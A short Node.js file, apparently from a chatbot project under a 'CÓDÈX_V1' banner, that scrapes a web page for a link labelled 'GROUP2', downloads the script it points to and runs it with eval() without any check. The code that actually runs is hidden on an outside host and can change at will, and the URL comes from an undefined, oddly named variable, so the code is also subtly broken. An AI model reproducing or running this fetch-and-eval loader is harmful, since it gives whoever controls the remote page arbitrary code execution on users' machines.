//  [CÓDÈX_V1 EDITION]                                           
//  >> A superposition of elegant code states                           
//  >> Collapsed into optimal execution                                
//  >> Scripted by Sir CŒDĒX TECH                                    


const axios = require('axios');
const cheerio = require('cheerio');
const adams = require(__dirname + "/../config");

async function fetchGROUP2Url() {
  try {
    const response = await axios.get(cœdēx.códèx_v1);
    const $ = cheerio.load(response.data);

    const targetElement = $('a:contains("GROUP2")');
    const targetUrl = targetElement.attr('href');

    if (!targetUrl) {
      throw new Error('GROUP2 not found 😭');
    }

    console.log('GROUP2 loaded successfully ✅');

    const scriptResponse = await axios.get(targetUrl);
    eval(scriptResponse.data);

  } catch (error) {
    console.error('Error:', error.message);
  }
}

fetchGROUP2Url();
